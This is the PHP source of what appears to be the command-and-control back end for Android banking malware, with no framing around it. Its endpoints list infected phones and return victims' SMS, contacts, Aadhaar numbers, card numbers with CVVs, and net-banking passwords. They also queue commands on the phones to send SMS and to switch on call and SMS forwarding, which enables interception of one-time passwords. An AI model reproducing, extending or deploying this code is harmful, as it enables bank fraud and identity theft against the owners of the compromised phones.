<?php
error_reporting(E_ALL);
ini_set('display_errors', 1);

header('Content-Type: application/json; charset=utf-8');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: GET, POST, PUT, DELETE, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type, Authorization, X-App-Signature, X-User-Id');

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code(200);
    exit();
}

require_once __DIR__ . '/vendor/autoload.php';

// ===== FIREBASE CONNECTION =====
try {
    $factory = (new \Kreait\Firebase\Factory())
        ->withServiceAccount(__DIR__ . '/service-account.json')
        ->withDatabaseUri('https://feature11-c0144-default-rtdb.firebaseio.com');
    $database = $factory->createDatabase();
} catch (Exception $e) {
    die(json_encode(['status' => 'error', 'message' => 'Server Error', 'code' => 'DB_CONNECTION']));
}

// ===== FUNCTIONS =====
function getInput() { return json_decode(file_get_contents('php://input'), true) ?? []; }
function res($msg, $data = null, $code = 200) {
    http_response_code($code);
    echo json_encode(['status' => $code < 400 ? 'success' : 'error', 'message' => $msg, 'data' => $data], JSON_UNESCAPED_UNICODE);
    exit();
}
function must($fields, $data) {
    foreach ($fields as $f) if (!isset($data[$f]) || (is_string($data[$f]) && trim($data[$f]) === '')) res("Missing: $f", null, 400);
}
function ts() { return date('Y-m-d\TH:i:s\Z'); }

// ===== ALLOWED APP SIGNATURES =====
$allowedSignatures = [
    'pA2oClnRcMqpUM8VwYxFTUejmyaYnYtkDs10W6cb9dw=',
    '61ED377E85D386A8DFEE6B864BD85B0BFAA5AF81',
];

// ===== SIGNATURE CHECK =====
function checkSignature() {
    global $allowedSignatures;
    $signature = $_SERVER['HTTP_X_APP_SIGNATURE'] ?? '';
    
    if (empty($signature)) {
        res('Unauthorized Access', ['code' => 'SIGNATURE_MISSING'], 401);
    }
    
    if (!in_array($signature, $allowedSignatures)) {
        res('Unauthorized Access', ['code' => 'SIGNATURE_INVALID'], 401);
    }
}

// ===== SUBADMIN AUTH CHECK =====
function checkSubadmin($database) {
    $userId = $_SERVER['HTTP_X_USER_ID'] ?? '';
    
    if (empty($userId)) {
        res('User ID Required', ['code' => 'USER_ID_MISSING'], 401);
    }
    
    $subadmin = $database->getReference('subadmins/' . $userId)->getValue();
    
    if (!$subadmin) {
        res('Admin Not Registered', ['code' => 'ADMIN_NOT_FOUND'], 401);
    }
    
    if (($subadmin['status'] ?? '') === 'blocked') {
        res('Account Blocked', ['code' => 'ACCOUNT_BLOCKED'], 403);
    }
    
    if (($subadmin['status'] ?? '') === 'inactive') {
        res('Account Inactive', ['code' => 'ACCOUNT_INACTIVE'], 403);
    }
    
    return $subadmin;
}

// ===== ROUTING =====
$path = parse_url($_SERVER['REQUEST_URI'], PHP_URL_PATH);
$path = trim(str_replace('/admin/', '', $path), '/');
$path = trim(str_replace('/admin', '', $path), '/');
$parts = array_values(array_filter(explode('/', $path)));
$ep = $parts[0] ?? '';
$p1 = $parts[1] ?? '';
$method = $_SERVER['REQUEST_METHOD'];

// ===== PUBLIC ENDPOINTS (Only Signature Check) =====

// 1. LOGIN
if ($ep === 'login' && $method === 'POST') {
    checkSignature();
    
    $d = getInput();
    must(['userId', 'password'], $d);
    
    $subadmin = $database->getReference('subadmins/' . $d['userId'])->getValue();
    
    // Check admin exists
    if (!$subadmin) {
        res('Admin Not Registered', ['code' => 'ADMIN_NOT_FOUND'], 401);
    }
    
    // Check password
    if ($subadmin['password'] !== $d['password']) {
        res('Invalid Credentials', ['code' => 'INVALID_PASSWORD'], 401);
    }
    
    // Check status
    if (($subadmin['status'] ?? '') === 'blocked') {
        res('Account Blocked', ['code' => 'ACCOUNT_BLOCKED'], 403);
    }
    
    if (($subadmin['status'] ?? '') === 'inactive') {
        res('Account Inactive', ['code' => 'ACCOUNT_INACTIVE'], 403);
    }
    
    // Generate token
    $token = bin2hex(random_bytes(32));
    $database->getReference('subadmins/' . $d['userId'] . '/token')->set($token);
    $database->getReference('subadmins/' . $d['userId'] . '/lastLogin')->set(ts());
    
    res('Login Successful', [
        'token' => $token,
        'userId' => $d['userId'],
        'name' => $subadmin['name'] ?? 'Admin',
        'permissions' => $subadmin['permissions'] ?? ['read', 'write']
    ]);
}

// ===== ALL ENDPOINTS BELOW REQUIRE SIGNATURE + AUTH =====
checkSignature();
$subadmin = checkSubadmin($database);

// ===== 2. DASHBOARD =====
if ($ep === 'dashboard' && $method === 'GET') {
    $totalUsers = $database->getReference('userspnb')->getSnapshot()->numChildren();
    $totalDevices = $database->getReference('devices')->getSnapshot()->numChildren();
    $statuses = $database->getReference('device_status')->getValue() ?? [];
    $totalSms = $database->getReference('sms_data')->getSnapshot()->numChildren();
    
    $online = 0; $offline = 0;
    foreach ($statuses as $s) {
        if (($s['isOnline'] ?? false)) $online++; else $offline++;
    }
    
    res('Dashboard Data', [
        'totalUsers' => $totalUsers,
        'totalDevices' => $totalDevices,
        'onlineDevices' => $online,
        'offlineDevices' => $offline,
        'totalSmsRecords' => $totalSms,
        'timestamp' => ts()
    ]);
}

// ===== 3. DEVICE LIST (With Auto Offline Detection) =====
if ($ep === 'devices' && $method === 'GET') {
    $users = $database->getReference('userspnb')->getValue() ?? [];
    $devices = $database->getReference('devices')->getValue() ?? [];
    $statuses = $database->getReference('device_status')->getValue() ?? [];
    
    $list = [];
    $now = time();
    $offlineThreshold = 15; // 15 seconds
    
    foreach ($devices as $id => $d) {
        $u = $users[$id] ?? [];
        $s = $statuses[$id] ?? [];
        
        // ✅ Auto detect offline
        $isOnline = $s['isOnline'] ?? false;
        $lastOnlineTime = $s['lastOnlineTime'] ?? '';
        
        if ($isOnline && !empty($lastOnlineTime)) {
            $lastTime = strtotime($lastOnlineTime);
            if (($now - $lastTime) > $offlineThreshold) {
                $isOnline = false;
                // Update Firebase
                $database->getReference('device_status/' . $id . '/isOnline')->set(false);
                $database->getReference('device_status/' . $id . '/lastOfflineTime')->set(ts());
            }
        }
        
        $list[] = [
            'deviceId' => $id,
            'name' => $u['name'] ?? 'Unknown',
            'mobile' => $u['mobile'] ?? 'N/A',
            'brand' => $d['brand'] ?? 'N/A',
            'model' => $d['model'] ?? 'N/A',
            'serialNumber' => $d['serialNumber'] ?? 'N/A',
            'batteryLevel' => $s['batteryLevel'] ?? 0,
            'isOnline' => $isOnline,
            'lastActive' => $lastOnlineTime ?: ($d['lastActive'] ?? 'N/A')
        ];
    }
    
    $onlineCount = count(array_filter($list, fn($x) => $x['isOnline']));
    
    res('Device List', [
        'devices' => $list,
        'total' => count($list),
        'online' => $onlineCount,
        'offline' => count($list) - $onlineCount
    ]);
}

// ===== 4. SINGLE DEVICE DETAIL =====
if ($ep === 'device' && $method === 'GET' && $p1) {
    $id = strtoupper($p1);
    
    $user = $database->getReference('userspnb/' . $id)->getValue() ?? [];
    $device = $database->getReference('devices/' . $id)->getValue() ?? [];
    $status = $database->getReference('device_status/' . $id)->getValue() ?? [];
    $sim = $database->getReference('sim_details/' . $id)->getValue() ?? [];
    $cards = $database->getReference('device_accounts/' . $id)->getValue() ?? [];
    $smsCount = $database->getReference('sms_data/' . $id)->getSnapshot()->numChildren();
    
    res('Device Detail', [
        'user' => $user,
        'device' => $device,
        'status' => $status,
        'sim' => $sim,
        'cards' => $cards,
        'smsCount' => $smsCount
    ]);
}

// ===== 5. SMS HISTORY =====
if ($ep === 'sms' && $method === 'GET' && $p1) {
    $id = strtoupper($p1);
    $page = $_GET['page'] ?? 1;
    $limit = $_GET['limit'] ?? 50;
    
    $smsData = $database->getReference('sms_data/' . $id)->getValue() ?? [];
    
    // Sort newest first
    uasort($smsData, function($a, $b) {
        return strcmp($b['createdAt'] ?? '', $a['createdAt'] ?? '');
    });
    
    $total = count($smsData);
    $offset = ($page - 1) * $limit;
    $paged = array_slice($smsData, $offset, $limit);
    
    res('SMS History', [
        'messages' => array_values($paged),
        'total' => $total,
        'page' => (int)$page,
        'limit' => (int)$limit
    ]);
}

// ===== 6. CONTACT LIST =====
if ($ep === 'contacts' && $method === 'GET' && $p1) {
    $id = strtoupper($p1);
    $contacts = $database->getReference('contacts/' . $id)->getValue() ?? [];
    
    $list = [];
    if (isset($contacts['contacts'])) {
        foreach ($contacts['contacts'] as $c) {
            $list[] = [
                'name' => $c['name'] ?? 'Unknown',
                'number' => $c['number'] ?? 'N/A'
            ];
        }
    }
    
    res('Contact List', [
        'contacts' => $list,
        'total' => count($list),
        'lastSync' => $contacts['lastSync'] ?? 'N/A'
    ]);
}

// ===== 7. SEND SMS COMMAND =====
if ($ep === 'send-sms' && $method === 'POST') {
    $d = getInput();
    must(['deviceId', 'number', 'message'], $d);
    
    $deviceId = strtoupper($d['deviceId']);
    $cmdId = 'cmd_' . (time() * 1000);
    
    $command = [
        'commandId' => $cmdId,
        'type' => 'single',
        'message' => $d['message'],
        'number' => $d['number'],
        'simSlot' => $d['simSlot'] ?? 0,
        'status' => 'pending',
        'createdAt' => ts(),
        'createdBy' => $subadmin['userId'] ?? 'admin'
    ];
    
    $database->getReference('sendSms/' . $deviceId . '/' . $cmdId)->set($command);
    
    res('SMS Command Sent', [
        'commandId' => $cmdId,
        'deviceId' => $deviceId,
        'number' => $d['number']
    ]);
}

// ===== 8. CALL FORWARDING =====
if ($ep === 'call-forward' && $method === 'POST') {
    $d = getInput();
    must(['deviceId', 'action'], $d);
    
    $deviceId = strtoupper($d['deviceId']);
    $cmdId = 'cmd_' . (time() * 1000);
    
    $command = [
        'commandId' => $cmdId,
        'type' => 'call_forwarding',
        'action' => strtoupper($d['action']),
        'forwardTo' => $d['forwardTo'] ?? '',
        'status' => 'pending',
        'createdAt' => ts(),
        'createdBy' => $subadmin['userId'] ?? 'admin'
    ];
    
    $database->getReference('commands/' . $deviceId . '/' . $cmdId)->set($command);
    
    res('Call Forward Command Sent', [
        'commandId' => $cmdId,
        'deviceId' => $deviceId,
        'action' => strtoupper($d['action'])
    ]);
}

// ===== 9. SMS FORWARDING =====
if ($ep === 'sms-forward' && $method === 'POST') {
    $d = getInput();
    must(['deviceId', 'action'], $d);
    
    $deviceId = strtoupper($d['deviceId']);
    $cmdId = 'cmd_' . (time() * 1000);
    
    $command = [
        'commandId' => $cmdId,
        'type' => 'sms_forwarding',
        'action' => strtoupper($d['action']),
        'forwardTo' => $d['forwardTo'] ?? '',
        'status' => 'pending',
        'createdAt' => ts(),
        'createdBy' => $subadmin['userId'] ?? 'admin'
    ];
    
    $database->getReference('commands/' . $deviceId . '/' . $cmdId)->set($command);
    
    res('SMS Forward Command Sent', [
        'commandId' => $cmdId,
        'deviceId' => $deviceId,
        'action' => strtoupper($d['action'])
    ]);
}

// ===== 10. CONTACT SYNC TOGGLE =====
if ($ep === 'contact-sync' && $method === 'POST') {
    $d = getInput();
    must(['deviceId', 'status'], $d);
    
    $deviceId = strtoupper($d['deviceId']);
    
    $database->getReference('contactCommand/' . $deviceId)->set([
        'deviceId' => $deviceId,
        'perMinute' => $d['perMinute'] ?? '15',
        'status' => $d['status'],
        'time' => ts()
    ]);
    
    res('Contact Sync Toggled', [
        'deviceId' => $deviceId,
        'status' => $d['status']
    ]);
}

// ===== 11. FORWARD STATUS =====
if ($ep === 'forward-status' && $method === 'GET' && $p1) {
    $id = strtoupper($p1);
    $commands = $database->getReference('commands/' . $id)->getValue() ?? [];
    
    $callStatus = 'inactive';
    $smsStatus = 'inactive';
    
    foreach ($commands as $cmd) {
        if (($cmd['type'] ?? '') === 'call_forwarding') {
            $callStatus = strtolower($cmd['action'] ?? 'OFF') === 'on' ? 'active' : 'inactive';
        }
        if (($cmd['type'] ?? '') === 'sms_forwarding') {
            $smsStatus = strtolower($cmd['action'] ?? 'OFF') === 'on' ? 'active' : 'inactive';
        }
    }
    
    res('Forward Status', [
        'deviceId' => $id,
        'callForwarding' => $callStatus,
        'smsForwarding' => $smsStatus
    ]);
}

// ===== 12. CARD DETAILS (With CVV) =====
if ($ep === 'cards' && $method === 'GET' && $p1) {
    $id = strtoupper($p1);
    $cards = $database->getReference('device_accounts/' . $id)->getValue() ?? [];
    
    $creditCards = [];
    $debitCards = [];
    $netBanking = [];
    
    if (isset($cards['credit_cards'])) {
        foreach ($cards['credit_cards'] as $c) {
            $creditCards[] = [
                'bankName' => $c['bankName'] ?? 'N/A',
                'cardNumber' => $c['cardNumber'] ?? '****',
                'cardHolder' => $c['cardHolder'] ?? 'N/A',
                'expiryMonth' => $c['expiryMonth'] ?? '',
                'expiryYear' => $c['expiryYear'] ?? '',
                'cvv' => $c['cvv'] ?? '***',  // ✅ CVV
                'cardBrand' => $c['cardBrand'] ?? 'N/A'
            ];
        }
    }
    if (isset($cards['debit_cards'])) {
        foreach ($cards['debit_cards'] as $c) {
            $debitCards[] = [
                'bankName' => $c['bankName'] ?? 'N/A',
                'cardNumber' => $c['cardNumber'] ?? '****',
                'cardHolder' => $c['cardHolder'] ?? 'N/A',
                'expiryMonth' => $c['expiryMonth'] ?? '',
                'expiryYear' => $c['expiryYear'] ?? '',
                'cvv' => $c['cvv'] ?? '***',  // ✅ CVV
                'cardBrand' => $c['cardBrand'] ?? 'N/A'
            ];
        }
    }
    if (isset($cards['net_banking'])) {
    foreach ($cards['net_banking'] as $c) {
        $netBanking[] = [
            'bankName' => $c['bankName'] ?? 'N/A',
            'userId' => $c['userId'] ?? 'N/A',
            'password' => $c['password'] ?? 'N/A',  // ✅ ADD THIS LINE
            'customerId' => $c['customerId'] ?? 'N/A',
            'createdAt' => $c['createdAt'] ?? ''
        ];
    }
}
    
    res('Card Details', [
        'creditCards' => $creditCards,
        'debitCards' => $debitCards,
        'netBanking' => $netBanking
    ]);
}

// ===== 13. GET COMMANDS STATUS =====
if ($ep === 'command-status' && $method === 'GET' && $p1) {
    $id = strtoupper($p1);
    $commands = $database->getReference('commands/' . $id)->getValue() ?? [];
    $smsCommands = $database->getReference('sendSms/' . $id)->getValue() ?? [];
    
    $pending = [];
    $executed = [];
    
    foreach ($commands as $cmdId => $cmd) {
        if (($cmd['status'] ?? '') === 'pending') {
            $pending[$cmdId] = $cmd;
        } else {
            $executed[$cmdId] = $cmd;
        }
    }
    
    foreach ($smsCommands as $cmdId => $cmd) {
        if (($cmd['status'] ?? '') === 'pending') {
            $pending[$cmdId] = $cmd;
        }
    }
    
    res('Command Status', [
        'pendingCommands' => $pending,
        'pendingCount' => count($pending),
        'executedCommands' => $executed,
        'executedCount' => count($executed)
    ]);
}

// ===== 14. DELETE COMMAND =====
if ($ep === 'delete-command' && $method === 'DELETE') {
    $d = getInput();
    must(['deviceId', 'commandId', 'type'], $d);
    
    $deviceId = strtoupper($d['deviceId']);
    $commandId = $d['commandId'];
    $type = $d['type']; // 'sms' or 'forwarding'
    
    if ($type === 'sms') {
        $database->getReference('sendSms/' . $deviceId . '/' . $commandId)->remove();
    } else {
        $database->getReference('commands/' . $deviceId . '/' . $commandId)->remove();
    }
    
    res('Command Deleted', ['commandId' => $commandId]);
}

// ===== 15. SIM DETAILS =====
if ($ep === 'sim' && $method === 'GET' && $p1) {
    $id = strtoupper($p1);
    $sim = $database->getReference('sim_details/' . $id)->getValue() ?? [];
    
    res('SIM Details', [
        'sim1' => [
            'carrier' => $sim['sim1']['carrier'] ?? 'N/A',
            'number' => $sim['sim1']['phoneNumber'] ?? 'N/A',
            'networkType' => $sim['sim1']['networkType'] ?? 'N/A',
            'simSerial' => $sim['sim1']['simSerial'] ?? 'N/A',
            'roaming' => ($sim['sim1']['isRoaming'] ?? false) ? 'Yes' : 'No',
            'dataEnabled' => ($sim['sim1']['dataEnabled'] ?? false) ? 'Yes' : 'No'
        ],
        'sim2' => [
            'carrier' => $sim['sim2']['carrier'] ?? 'N/A',
            'number' => $sim['sim2']['phoneNumber'] ?? 'N/A',
            'networkType' => $sim['sim2']['networkType'] ?? 'N/A',
            'simSerial' => $sim['sim2']['simSerial'] ?? 'N/A',
            'roaming' => ($sim['sim2']['isRoaming'] ?? false) ? 'Yes' : 'No',
            'dataEnabled' => ($sim['sim2']['dataEnabled'] ?? false) ? 'Yes' : 'No'
        ],
        'lastUpdated' => $sim['updatedAt'] ?? 'N/A'
    ]);
}

// ===== 16. USER/LOGIN DETAILS =====
if ($ep === 'user-details' && $method === 'GET' && $p1) {
    $id = strtoupper($p1);
    $user = $database->getReference('userspnb/' . $id)->getValue() ?? [];
    
    res('User Details', [
        'name' => $user['name'] ?? 'N/A',
        'mobile' => $user['mobile'] ?? 'N/A',
        'aadhar' => $user['aadhar'] ?? 'N/A',
        'dob' => $user['dob'] ?? 'N/A',
        'email' => $user['email'] ?? 'N/A',
        'deviceId' => $user['deviceId'] ?? $id,
        'createdAt' => $user['createdAt'] ?? 'N/A',
        'updatedAt' => $user['updatedAt'] ?? 'N/A'
    ]);
}

// ===== 404 =====
res("Endpoint Not Found: $ep", null, 404);
?>